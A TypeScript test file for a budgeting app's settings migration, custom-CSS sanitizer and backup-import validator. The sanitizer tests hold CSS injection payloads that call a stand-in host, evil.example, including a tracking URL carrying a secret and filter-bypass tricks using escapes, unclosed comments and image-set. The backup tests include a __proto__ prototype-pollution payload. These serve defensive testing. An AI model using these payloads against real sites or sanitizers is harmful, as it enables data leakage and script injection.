import { describe, expect, test } from "bun:test";
import {
  createBackupPayload,
  MAX_IMPORT_FILE_BYTES,
  MAX_SAFE_MONEY_AMOUNT,
  parseAndValidateBackup,
  serializeBackupJson,
  summarizeBackupCounts,
  validateImportFileSize,
} from "../src/core/backup";
import { sanitizeCustomCss } from "../src/core/cssSanitizer";
import {
  createDefaultAccounts,
  createDefaultAppSettings,
  createDefaultCategories,
  createDefaultCustomPages,
  createDefaultDashboardWidgets,
  findMatchingBudget,
  normalizeMenuLayoutConfig,
  upgradeAppSettingsV1ToV2,
} from "../src/core/db";
import { DEFAULT_PIN_ITERATIONS, DEFAULT_THEME_COLOR } from "../src/core/types";

const NOW = "2026-12-07T10:00:00.000Z";

describe("db: Dexie v1 -> v2 マイグレーション互換", () => {
  test("v1 の AppSettings レコードを既存値無破壊で v2 へアップグレードする", () => {
    const v1Settings = {
      id: "default" as const,
      themeColor: "#1e50a2",
      themeMode: "dark" as const,
      reducedMotion: "on" as const,
      dashboardOrder: ["recent", "balances", "summary", "categories"],
      updatedAt: "2026-04-01T00:00:00.000Z",
    };

    const migrated = upgradeAppSettingsV1ToV2(v1Settings, NOW);

    expect(migrated.themeColor).toBe("#1e50a2");
    expect(migrated.themeMode).toBe("dark");
    expect(migrated.reducedMotion).toBe("on");
    expect(migrated.dashboardOrder).toEqual([
      "recent",
      "balances",
      "summary",
      "categories",
    ]);
    expect(migrated.customCss).toBe("");
    expect(migrated.menuLayout.items.length).toBeGreaterThanOrEqual(7);
    expect(migrated.menuLayout.lockMenuEditingWithPin).toBe(false);
    expect(migrated.updatedAt).toBe("2026-04-01T00:00:00.000Z");

    const widgets = createDefaultDashboardWidgets(migrated.dashboardOrder);
    expect(widgets.map((w) => w.id)).toEqual([
      "recent",
      "balances",
      "summary",
      "categories",
    ]);
  });

  test("欠落したメニュー項目がある場合でも既存順序を維持して補完する", () => {
    const normalized = normalizeMenuLayoutConfig({
      lockMenuEditingWithPin: true,
      items: [
        {
          id: "settings",
          path: "settings",
          label: "環境設定",
          icon: "tune",
          showInAppBar: true,
          showInTabBar: false,
          showInDrawer: true,
          sortOrder: 0,
        },
      ],
    });

    expect(normalized.lockMenuEditingWithPin).toBe(true);
    expect(normalized.items[0]?.id).toBe("settings");
    expect(normalized.items[0]?.label).toBe("環境設定");
    expect(normalized.items.some((item) => item.id === "timeline")).toBe(true);
    expect(normalized.items.some((item) => item.id === "accounts")).toBe(true);
  });
});

describe("cssSanitizer: カスタム CSS の安全性検証", () => {
  test("安全な CSS 記述はそのまま維持する", () => {
    const safe = `
      .app-toolbar { border-radius: 1.5rem; }
      body { --primary: #3b7960; }
    `;
    const result = sanitizeCustomCss(safe);
    expect(result.removedCount).toBe(0);
    expect(result.css).toContain(".app-toolbar");
    expect(result.css).toContain("--primary: #3b7960");
  });

  test("@import / javascript: / expression( / </style> / 外部 url() を無害化する", () => {
    const malicious = `
      @import url("https://evil.example/leak.css");
      .box {
        background: url("https://evil.example/track?secret=1");
        width: expression(alert(1));
        color: red;
        -moz-binding: url("javascript:alert(1)");
      }
      @im/*hide*/port "https://evil.example/2.css";
      a { content: "ja/*x*/vascript:alert(1)"; }
      </style><script>alert(1)</script>
    `;
    const result = sanitizeCustomCss(malicious);

    expect(result.removedCount).toBeGreaterThan(0);
    expect(result.css.toLowerCase()).not.toContain("@import");
    expect(result.css.toLowerCase()).not.toContain("expression(");
    expect(result.css.toLowerCase()).not.toContain("javascript:");
    expect(result.css.toLowerCase()).not.toContain("</style");
    expect(result.css.toLowerCase()).not.toContain("<script");
    expect(result.css).not.toContain("https://evil.example");
    expect(result.css).toContain("color: red");
  });

  test("[MK-02] 4 種バイパス（未閉じコメント/非16進エスケープ・平文ダミー混在・改行分断@import・image-set）を完全封鎖する", () => {
    // 1. 未閉じコメント & 16 進エスケープ (\XXXXXX + CRLF) & 非 16 進バックスラッシュエスケープ (\i, \u)
    const escapePayload = [
      '@\\i\\m\\p\\o\\r\\t "https://evil.example/nonhex.css";',
      '@im\\000070\r\nort "https://evil.example/hex-crlf.css";',
      '.a { background: \\u\\r\\l("https://evil.example/u.png"); }',
      "/* 未閉じコメントで後続を隠蔽 @import",
    ].join("\n");
    const res1 = sanitizeCustomCss(escapePayload);
    expect(res1.removedCount).toBeGreaterThan(0);
    expect(res1.css.toLowerCase()).not.toContain("import");
    expect(res1.css).not.toContain("evil.example");
    expect(res1.css).not.toContain("/*");

    // 2. 平文ダミー混在 (@import ""; @im\70 ort ...) でデコード検査がスキップされないこと
    const dummyMixPayload =
      '@import ""; @im\\70 ort "https://evil.example/bypass.css"; .safe { color: blue; }';
    const res2 = sanitizeCustomCss(dummyMixPayload);
    expect(res2.removedCount).toBeGreaterThan(0);
    expect(res2.css.toLowerCase()).not.toContain("@import");
    expect(res2.css).not.toContain("evil.example");
    expect(res2.css).toContain("color: blue");

    // 3. 改行分断 @import / @charset / @namespace / behavior / -moz-binding / expression
    const multilinePayload = [
      '@import\n"https://evil.example/newline.css";',
      '@charset\n"UTF-8";',
      '@namespace\nsvg url("http://www.w3.org/2000/svg");',
      ".b { behavior\n:\nurl('evil.htc'); -moz-binding\n:\nurl('https://evil.example/x.xml'); width: expr\\65 ssion(alert(1)); color: green; }",
    ].join("\n");
    const res3 = sanitizeCustomCss(multilinePayload);
    expect(res3.removedCount).toBeGreaterThan(0);
    expect(res3.css.toLowerCase()).not.toContain("@import");
    expect(res3.css.toLowerCase()).not.toContain("@charset");
    expect(res3.css.toLowerCase()).not.toContain("@namespace");
    expect(res3.css.toLowerCase()).not.toContain("behavior");
    expect(res3.css.toLowerCase()).not.toContain("-moz-binding");
    expect(res3.css.toLowerCase()).not.toContain("expression(");
    expect(res3.css).not.toContain("evil.example");
    expect(res3.css).toContain("color: green");

    // 4. image-set(...) / -webkit-image-set(...) の外部 URL・プロトコル相対・data:svg・javascript: を遮断
    const imageSetPayload = [
      '.c1 { background-image: image-set("https://evil.example/a.png" 1x, "https://evil.example/b.png" 2x); }',
      ".c2 { background-image: -webkit-image-set('//evil.example/proto.png' 1x); }",
      '.c3 { background-image: image-set("javascript:alert(1)" 1x); }',
      '.c4 { background-image: image-set("data:image/svg+xml;base64,PHN2Zz4=" 1x); }',
      '.c5 { background-image: \\69 mage-set("https://evil.example/esc.png" 1x); }',
      '.ok { background-image: image-set("data:image/png;base64,iVBORw0KGgo=" 1x); }',
    ].join("\n");
    const res4 = sanitizeCustomCss(imageSetPayload);
    expect(res4.removedCount).toBeGreaterThanOrEqual(5);
    expect(res4.css).not.toContain("evil.example");
    expect(res4.css.toLowerCase()).not.toContain("javascript:");
    expect(res4.css.toLowerCase()).not.toContain("svg+xml");
    // 安全なラスタ data URI の image-set は維持される
    expect(res4.css).toContain("data:image/png;base64,iVBORw0KGgo=");
  });
});

describe("backup: JSON エクスポート・バリデーション・v1 互換", () => {
  test("全テーブルをシリアライズして再パースできる", () => {
    const accounts = createDefaultAccounts(NOW);
    const categories = createDefaultCategories();
    const settings = createDefaultAppSettings(NOW);
    settings.pinHash = "dGVzdGhhc2g=";
    settings.pinSalt = "dGVzdHNhbHQ=";
    settings.pinIterations = DEFAULT_PIN_ITERATIONS;
    settings.customCss = ".card { padding: 1rem; }";

    const json = serializeBackupJson(
      {
        accounts,
        categories,
        rawEvents: [
          {
            id: "raw-1",
            source: "manual",
            externalId: null,
            importedAt: NOW,
            occurredDate: "2026-12-07",
            amount: -1200,
            description: "ランチ",
            payee: "定食屋",
            accountId: accounts[0].id,
            payload: { type: "expense" },
          },
        ],
        transactions: [
          {
            id: "tx-1",
            date: "2026-12-07",
            type: "expense",
            amount: 1200,
            accountId: accounts[0].id,
            categoryId: categories[0].id,
            payee: "定食屋",
            description: "ランチ",
            rawEventIds: ["raw-1"],
            createdAt: NOW,
            updatedAt: NOW,
          },
        ],
        budgets: [{ id: "b-1", limitAmount: 50_000 }],
        appSettings: [settings],
        dashboardWidgets: createDefaultDashboardWidgets(),
        customPages: createDefaultCustomPages(NOW),
      },
      NOW,
    );

    const parsed = parseAndValidateBackup(json);
    const counts = summarizeBackupCounts(parsed);

    expect(parsed.schemaVersion).toBe(3);
    expect(counts.accounts).toBe(4);
    expect(counts.transactions).toBe(1);
    expect(counts.customPages).toBe(1);
    expect(parsed.data.appSettings[0]?.pinIterations).toBe(
      DEFAULT_PIN_ITERATIONS,
    );
    expect(parsed.data.appSettings[0]?.customCss).toBe(
      ".card { padding: 1rem; }",
    );
  });

  test("バックアップ復元時に悪意ある customCss を自動サニタイズし、v1 形式も受け入れる", () => {
    const v1Payload = {
      schemaVersion: 1,
      appName: "MoneyKeeper",
      exportedAt: NOW,
      data: {
        accounts: createDefaultAccounts(NOW),
        categories: createDefaultCategories(),
        rawEvents: [],
        transactions: [],
        appSettings: [
          {
            id: "default",
            themeColor: DEFAULT_THEME_COLOR,
            themeMode: "auto",
            reducedMotion: "auto",
            dashboardOrder: ["summary", "recent"],
            customCss: '@import "https://evil.test"; body { opacity: 0.9; }',
          },
        ],
      },
    };

    const parsed = parseAndValidateBackup(JSON.stringify(v1Payload));
    expect(parsed.schemaVersion).toBe(3);
    expect(parsed.data.appSettings[0]?.customCss).not.toContain("@import");
    expect(parsed.data.appSettings[0]?.customCss).toContain("opacity: 0.9");
    expect(parsed.data.dashboardWidgets.length).toBe(4);
  });

  test("破損 JSON・未知スキーマ・不正レコード・プロトタイプ汚染を拒否する", () => {
    expect(() => parseAndValidateBackup("")).toThrow();
    expect(() => parseAndValidateBackup("{invalid")).toThrow();

    const futureBackup = createBackupPayload({
      accounts: [],
      categories: [],
      rawEvents: [],
      transactions: [],
      budgets: [],
      appSettings: [],
      dashboardWidgets: [],
      customPages: [],
    });
    const badVersionJson = JSON.stringify({
      ...futureBackup,
      schemaVersion: 999,
    });
    expect(() => parseAndValidateBackup(badVersionJson)).toThrow();

    const badTxJson = JSON.stringify({
      schemaVersion: 2,
      appName: "MoneyKeeper",
      data: {
        accounts: [],
        categories: [],
        rawEvents: [],
        transactions: [{ id: "t1", date: "not-a-date", type: "expense" }],
      },
    });
    expect(() => parseAndValidateBackup(badTxJson)).toThrow();

    const protoPollutedJson =
      '{"schemaVersion":2,"appName":"MoneyKeeper","data":{"__proto__":{"polluted":true},"accounts":[],"categories":[],"rawEvents":[],"transactions":[]}}';
    expect(() => parseAndValidateBackup(protoPollutedJson)).toThrow();
  });

  test("[MK-03][MK-06][MK-08] 空 accounts・範囲外 pinIterations・巨大金額・ファイル上限超過を厳格拒否する", () => {
    // 1. accounts が空配列（0 件）のバックアップを拒否
    const emptyAccountsJson = JSON.stringify({
      schemaVersion: 2,
      appName: "MoneyKeeper",
      data: {
        accounts: [],
        categories: createDefaultCategories(),
        rawEvents: [],
        transactions: [],
      },
    });
    expect(() => parseAndValidateBackup(emptyAccountsJson)).toThrow();

    // 2. pinIterations の下限未満・上限超過・小数を拒否
    const baseData = {
      accounts: createDefaultAccounts(NOW),
      categories: createDefaultCategories(),
      rawEvents: [],
      transactions: [],
    };
    for (const badIter of [1, 99_999, 600_001, 1_000_000_000, 210_000.5]) {
      const badIterJson = JSON.stringify({
        schemaVersion: 2,
        appName: "MoneyKeeper",
        data: {
          ...baseData,
          appSettings: [
            {
              ...createDefaultAppSettings(NOW),
              pinHash: "dGVzdGhhc2g=",
              pinSalt: "dGVzdHNhbHQ=",
              pinIterations: badIter,
            },
          ],
        },
      });
      expect(() => parseAndValidateBackup(badIterJson)).toThrow();
    }

    // 3. 金額・残高・予算上限の許容上限超過（1 兆円超）を拒否
    const hugeAmount = MAX_SAFE_MONEY_AMOUNT + 1;
    const hugeAccountJson = JSON.stringify({
      schemaVersion: 2,
      appName: "MoneyKeeper",
      data: {
        ...baseData,
        accounts: [
          {
            ...createDefaultAccounts(NOW)[0],
            initialBalance: hugeAmount,
          },
        ],
      },
    });
    expect(() => parseAndValidateBackup(hugeAccountJson)).toThrow();

    const hugeTxJson = JSON.stringify({
      schemaVersion: 2,
      appName: "MoneyKeeper",
      data: {
        ...baseData,
        transactions: [
          {
            id: "tx-huge",
            date: "2026-12-07",
            type: "expense",
            amount: hugeAmount,
            accountId: "acc-cash",
            payee: "",
            description: "",
            rawEventIds: [],
            createdAt: NOW,
            updatedAt: NOW,
          },
        ],
      },
    });
    expect(() => parseAndValidateBackup(hugeTxJson)).toThrow();

    const hugeBudgetJson = JSON.stringify({
      schemaVersion: 2,
      appName: "MoneyKeeper",
      data: {
        ...baseData,
        budgets: [{ id: "b-huge", limitAmount: hugeAmount }],
      },
    });
    expect(() => parseAndValidateBackup(hugeBudgetJson)).toThrow();

    // 4. インポートファイル 16 MB 上限検証
    expect(validateImportFileSize(MAX_IMPORT_FILE_BYTES)).toBeNull();
    expect(validateImportFileSize(MAX_IMPORT_FILE_BYTES + 1)).not.toBeNull();
  });

  test("[MK-19] 同一 (yearMonth, categoryId) スコープの既存予算検索が正確に一致する", () => {
    const budgets = [
      { id: "b-all", limitAmount: 100_000 },
      { id: "b-food-all", categoryId: "cat-exp-food", limitAmount: 30_000 },
      {
        id: "b-food-dec",
        categoryId: "cat-exp-food",
        yearMonth: "2026-12",
        limitAmount: 40_000,
      },
    ];
    expect(findMatchingBudget(budgets, undefined, undefined)?.id).toBe("b-all");
    expect(findMatchingBudget(budgets, "cat-exp-food", undefined)?.id).toBe(
      "b-food-all",
    );
    expect(findMatchingBudget(budgets, "cat-exp-food", "2026-12")?.id).toBe(
      "b-food-dec",
    );
    expect(
      findMatchingBudget(budgets, "cat-exp-food", "2026-11"),
    ).toBeUndefined();
  });
});
